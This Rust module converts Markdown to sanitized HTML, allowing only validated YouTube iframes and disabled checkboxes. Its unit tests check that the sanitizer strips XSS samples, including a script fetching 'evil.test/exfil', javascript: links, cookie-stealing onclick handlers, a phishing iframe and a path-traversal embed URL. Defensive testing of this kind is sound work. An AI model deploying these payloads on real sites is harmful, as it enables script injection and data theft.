use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;

use pulldown_cmark::{Options, Parser};
use regex::Regex;
use url::Url;

static IFRAME_BLOCK_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?is)<iframe\b[^>]*>.*?</iframe>").expect("valid iframe block regex")
});

static IFRAME_SRC_ATTR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\bsrc\s*=\s*"([^"]*)""#).expect("valid iframe src attribute regex")
});

static INPUT_TAG_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)<input\b[^>]*>").expect("valid input tag regex"));

static INPUT_CHECKBOX_TYPE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\btype\s*=\s*"checkbox""#).expect("valid input checkbox type regex")
});

static INPUT_DISABLED_ATTR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\bdisabled(?:\s*=\s*"[^"]*"|\s|/|>)"#)
        .expect("valid input disabled attribute regex")
});

fn is_valid_video_id_token(candidate: &str) -> bool {
    let len = candidate.len();
    (6..=20).contains(&len)
        && candidate
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

/// Extracts and validates a YouTube video ID (`[A-Za-z0-9_-]{6,20}`) from either a bare ID
/// or a YouTube watch, short (`youtu.be`), shorts, live, or embed URL.
pub fn extract_youtube_video_id(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }

    if is_valid_video_id_token(trimmed) {
        return Some(trimmed.to_string());
    }

    let normalized_url = if trimmed.contains("://") {
        trimmed.to_string()
    } else if trimmed.starts_with("youtube.com/")
        || trimmed.starts_with("www.youtube.com/")
        || trimmed.starts_with("m.youtube.com/")
        || trimmed.starts_with("youtu.be/")
        || trimmed.starts_with("youtube-nocookie.com/")
        || trimmed.starts_with("www.youtube-nocookie.com/")
    {
        format!("https://{trimmed}")
    } else {
        return None;
    };

    let parsed = Url::parse(&normalized_url).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return None;
    }

    let host = parsed.host_str()?.to_ascii_lowercase();
    let candidate = match host.as_str() {
        "youtu.be" => parsed.path_segments()?.find(|s| !s.is_empty())?.to_string(),
        "youtube.com"
        | "www.youtube.com"
        | "m.youtube.com"
        | "youtube-nocookie.com"
        | "www.youtube-nocookie.com" => {
            if let Some((_, v)) = parsed.query_pairs().find(|(k, _)| k == "v") {
                v.into_owned()
            } else {
                let segs: Vec<&str> = parsed
                    .path_segments()?
                    .filter(|s| !s.is_empty())
                    .collect();
                if segs.len() >= 2 && matches!(segs[0], "embed" | "shorts" | "live" | "v") {
                    segs[1].to_string()
                } else {
                    return None;
                }
            }
        }
        _ => return None,
    };

    if is_valid_video_id_token(&candidate) {
        Some(candidate)
    } else {
        None
    }
}

pub(crate) fn is_allowed_youtube_embed_src(raw_src: &str) -> bool {
    let trimmed = raw_src.trim();
    if !trimmed.starts_with("https://www.youtube.com/embed/")
        && !trimmed.starts_with("https://www.youtube-nocookie.com/embed/")
    {
        return false;
    }
    // Reject raw path-traversal segments before URL canonicalization as well as after
    if trimmed.contains("..") || trimmed.contains('\\') {
        return false;
    }

    let Ok(parsed) = Url::parse(trimmed) else {
        return false;
    };
    if parsed.scheme() != "https"
        || !parsed.username().is_empty()
        || parsed.password().is_some()
        || parsed.port().is_some()
    {
        return false;
    }
    if !matches!(
        parsed.host_str(),
        Some("www.youtube.com" | "www.youtube-nocookie.com")
    ) {
        return false;
    }

    let Some(video_id) = parsed.path().strip_prefix("/embed/") else {
        return false;
    };
    is_valid_video_id_token(video_id)
}

fn strip_disallowed_iframes(sanitized_html: &str) -> String {
    if !sanitized_html.contains("<iframe") {
        return sanitized_html.to_string();
    }

    IFRAME_BLOCK_RE
        .replace_all(sanitized_html, |caps: &regex::Captures<'_>| {
            let block = &caps[0];
            let open_tag_end = block.find('>').unwrap_or(block.len());
            let open_tag = &block[..open_tag_end];
            let valid_src = IFRAME_SRC_ATTR_RE
                .captures(open_tag)
                .and_then(|c| c.get(1))
                .is_some_and(|m| is_allowed_youtube_embed_src(m.as_str()));

            if valid_src {
                block.to_string()
            } else {
                String::new()
            }
        })
        .into_owned()
}

fn strip_disallowed_inputs(sanitized_html: &str) -> String {
    if !sanitized_html.contains("<input") {
        return sanitized_html.to_string();
    }

    INPUT_TAG_RE
        .replace_all(sanitized_html, |caps: &regex::Captures<'_>| {
            let tag = &caps[0];
            if INPUT_CHECKBOX_TYPE_RE.is_match(tag) && INPUT_DISABLED_ATTR_RE.is_match(tag) {
                tag.to_string()
            } else {
                String::new()
            }
        })
        .into_owned()
}

/// Compiles GFM Markdown (tables, strikethrough, tasklists, heading attributes) into
/// sanitized semantic HTML via `pulldown-cmark` + `ammonia::Builder`, optionally appending
/// a responsive YouTube `<figure class="video-embed"><iframe ...>` embed.
pub fn compile_article_html(markdown: &str, youtube_video_id: Option<&str>) -> String {
    let opts = Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_HEADING_ATTRIBUTES;
    let parser = Parser::new_ext(markdown, opts);

    let mut raw_html = String::with_capacity(markdown.len() + 256);
    pulldown_cmark::html::push_html(&mut raw_html, parser);

    if let Some(vid) = youtube_video_id.and_then(extract_youtube_video_id) {
        let std_embed = format!("https://www.youtube.com/embed/{vid}");
        let nocookie_embed = format!("https://www.youtube-nocookie.com/embed/{vid}");
        if !raw_html.contains(&std_embed) && !raw_html.contains(&nocookie_embed) {
            if !raw_html.is_empty() && !raw_html.ends_with('\n') {
                raw_html.push('\n');
            }
            raw_html.push_str(&format!(
                r#"<figure class="video-embed"><iframe src="{std_embed}" title="YouTube video player" loading="lazy" allowfullscreen></iframe></figure>"#
            ));
            raw_html.push('\n');
        }
    }

    let allowed_tags: HashSet<&str> = [
        "h1",
        "h2",
        "h3",
        "h4",
        "h5",
        "h6",
        "p",
        "ul",
        "ol",
        "li",
        "a",
        "strong",
        "em",
        "del",
        "code",
        "pre",
        "blockquote",
        "hr",
        "br",
        "img",
        "figure",
        "figcaption",
        "table",
        "thead",
        "tbody",
        "tr",
        "th",
        "td",
        "input",
        "iframe",
    ]
    .into_iter()
    .collect();

    let mut tag_attrs: HashMap<&str, HashSet<&str>> = HashMap::new();
    for heading in ["h1", "h2", "h3", "h4", "h5", "h6"] {
        tag_attrs.insert(heading, ["id", "class"].into_iter().collect());
    }
    tag_attrs.insert("a", ["href", "title"].into_iter().collect());
    tag_attrs.insert(
        "img",
        ["src", "alt", "title", "width", "height", "loading"]
            .into_iter()
            .collect(),
    );
    tag_attrs.insert("figure", ["class"].into_iter().collect());
    tag_attrs.insert("figcaption", ["class"].into_iter().collect());
    tag_attrs.insert("code", ["class"].into_iter().collect());
    tag_attrs.insert("pre", ["class"].into_iter().collect());
    tag_attrs.insert("ol", ["start"].into_iter().collect());
    tag_attrs.insert(
        "th",
        ["align", "colspan", "rowspan"].into_iter().collect(),
    );
    tag_attrs.insert(
        "td",
        ["align", "colspan", "rowspan"].into_iter().collect(),
    );
    tag_attrs.insert(
        "input",
        ["type", "checked", "disabled"].into_iter().collect(),
    );
    tag_attrs.insert(
        "iframe",
        [
            "src",
            "title",
            "loading",
            "allowfullscreen",
            "allow",
            "width",
            "height",
            "referrerpolicy",
        ]
        .into_iter()
        .collect(),
    );

    let mut builder = ammonia::Builder::default();
    builder
        .tags(allowed_tags)
        .clean_content_tags(["script", "style"].into_iter().collect())
        .tag_attributes(tag_attrs)
        .url_schemes(["http", "https", "mailto"].into_iter().collect())
        .url_relative(ammonia::UrlRelative::PassThrough)
        .link_rel(Some("noopener noreferrer"))
        .attribute_filter(|element, attribute, value| {
            if element == "iframe" && attribute == "src" {
                if is_allowed_youtube_embed_src(value) {
                    Some(Cow::Borrowed(value))
                } else {
                    None
                }
            } else if element == "input" && attribute == "type" {
                if value.eq_ignore_ascii_case("checkbox") {
                    Some(Cow::Borrowed("checkbox"))
                } else {
                    None
                }
            } else {
                Some(Cow::Borrowed(value))
            }
        });

    let sanitized = builder.clean(&raw_html).to_string();
    let without_bad_iframes = strip_disallowed_iframes(&sanitized);
    strip_disallowed_inputs(&without_bad_iframes)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn compiles_gfm_tables_strikethrough_tasklists_heading_attrs_and_valid_youtube_embed() {
        let md = "\
## Pricing & Credits {#pricing-credits}

Compare ~~legacy~~ current endpoint costs:

| Endpoint | Credits | Latency |
| :--- | :---: | ---: |
| Company Enrichment | 1 credit | 140ms |
| Waterfall Email | 2 credits | 320ms |

- [x] Verify API token
- [ ] Configure webhook endpoint
";

        let html = compile_article_html(md, Some("dQw4w9WgXcQ"));

        assert!(
            html.contains(r#"<h2 id="pricing-credits">Pricing &amp; Credits</h2>"#),
            "expected heading attribute id preserved, got: {html}"
        );
        assert!(
            html.contains("<del>legacy</del>"),
            "expected GFM strikethrough <del>, got: {html}"
        );
        assert!(html.contains("<table>"), "expected GFM <table>, got: {html}");
        assert!(html.contains("<thead>"), "expected GFM <thead>, got: {html}");
        assert!(html.contains("<tbody>"), "expected GFM <tbody>, got: {html}");
        assert!(
            html.contains("<th>Endpoint</th>") || html.contains(">Endpoint</th>"),
            "expected <th>Endpoint</th>, got: {html}"
        );
        assert!(
            html.contains("<td>1 credit</td>") || html.contains(">1 credit</td>"),
            "expected <td>1 credit</td>, got: {html}"
        );
        assert_eq!(
            html.matches("<input").count(),
            2,
            "expected 2 GFM tasklist checkbox <input> elements preserved, got: {html}"
        );
        assert_eq!(
            html.matches("checked").count(),
            1,
            "expected 1 checked tasklist checkbox and 1 unchecked checkbox, got: {html}"
        );
        assert!(
            html.contains(r#"type="checkbox""#) && html.contains("disabled"),
            "expected disabled checkbox attributes on tasklist inputs, got: {html}"
        );
        assert!(
            html.contains(r#"<figure class="video-embed"><iframe"#)
                && html.contains(r#"src="https://www.youtube.com/embed/dQw4w9WgXcQ""#)
                && html.contains(r#"title="YouTube video player""#)
                && html.contains(r#"loading="lazy""#)
                && html.contains("allowfullscreen"),
            "expected responsive YouTube figure/iframe embed, got: {html}"
        );
    }

    #[test]
    fn extracts_youtube_video_id_from_direct_id_or_full_urls_and_rejects_bad_inputs() {
        assert_eq!(
            extract_youtube_video_id("dQw4w9WgXcQ").as_deref(),
            Some("dQw4w9WgXcQ")
        );
        assert_eq!(
            extract_youtube_video_id("https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s")
                .as_deref(),
            Some("dQw4w9WgXcQ")
        );
        assert_eq!(
            extract_youtube_video_id("https://youtu.be/AbC_123-xyZ?si=test").as_deref(),
            Some("AbC_123-xyZ")
        );
        assert_eq!(
            extract_youtube_video_id("https://www.youtube-nocookie.com/embed/AbC_123-xyZ")
                .as_deref(),
            Some("AbC_123-xyZ")
        );

        // Rejects too-short, bad chars, or non-YouTube domains
        assert_eq!(extract_youtube_video_id("short"), None);
        assert_eq!(extract_youtube_video_id("bad\"onclick=alert(1)"), None);
        assert_eq!(
            extract_youtube_video_id("https://evil.test/watch?v=dQw4w9WgXcQ"),
            None
        );

        let html_with_full_url = compile_article_html(
            "## Walkthrough\n\nWatch the setup guide.",
            Some("https://www.youtube.com/watch?v=AbC_123-xyZ"),
        );
        assert!(
            html_with_full_url.contains(r#"src="https://www.youtube.com/embed/AbC_123-xyZ""#),
            "expected full YouTube URL extracted into embed src, got: {html_with_full_url}"
        );

        let html_with_invalid_vid = compile_article_html(
            "## Walkthrough\n\nNo valid video.",
            Some("https://evil.test/embed/notyoutube"),
        );
        assert!(
            !html_with_invalid_vid.contains("<iframe"),
            "invalid youtube_video_id must not inject iframe: {html_with_invalid_vid}"
        );
    }

    #[test]
    fn strips_non_youtube_iframes_scripts_javascript_urls_and_event_handlers() {
        let untrusted_md = r#"## Security Audit

Safe paragraph with [valid link](https://acmeapi.example/docs) and [xss link](javascript:alert('xss')).

<img src="https://assets.acmeapi.example/diagram.webp" alt="Architecture diagram" onclick="stealCookies()" onerror="alert(1)">

<script>window.fetch('https://evil.test/exfil')</script>

<input type="text" value="phish-field">
<input type="checkbox" onclick="evil()">

<iframe src="https://evil.test/phish" title="Evil Frame"></iframe>
<iframe src="https://www.youtube.com/embed/../../evil"></iframe>
<iframe>fallback</iframe>
<iframe src="https://www.youtube-nocookie.com/embed/Valid_ID99" title="Nocookie Demo" onclick="evil()"></iframe>
"#;

        let html = compile_article_html(untrusted_md, None);

        assert!(!html.contains("<script"), "must strip <script>: {html}");
        assert!(
            !html.contains("exfil"),
            "must strip script body content: {html}"
        );
        assert!(
            !html.contains("javascript:"),
            "must strip javascript: URLs: {html}"
        );
        assert!(
            !html.contains("onclick"),
            "must strip onclick attributes: {html}"
        );
        assert!(
            !html.contains("onerror"),
            "must strip onerror attributes: {html}"
        );
        assert!(
            !html.contains("evil.test"),
            "must strip evil.test iframe: {html}"
        );
        assert!(
            !html.contains("../.."),
            "must strip path-traversal iframe: {html}"
        );
        assert!(
            !html.contains("<input"),
            "must strip non-checkbox and non-disabled <input> elements: {html}"
        );

        // Valid youtube-nocookie iframe remains, and is the ONLY iframe present
        assert_eq!(
            html.matches("<iframe").count(),
            1,
            "expected only the 1 valid youtube-nocookie iframe to survive, got: {html}"
        );
        assert!(
            html.contains(r#"src="https://www.youtube-nocookie.com/embed/Valid_ID99""#),
            "expected valid youtube-nocookie iframe preserved, got: {html}"
        );
    }
}
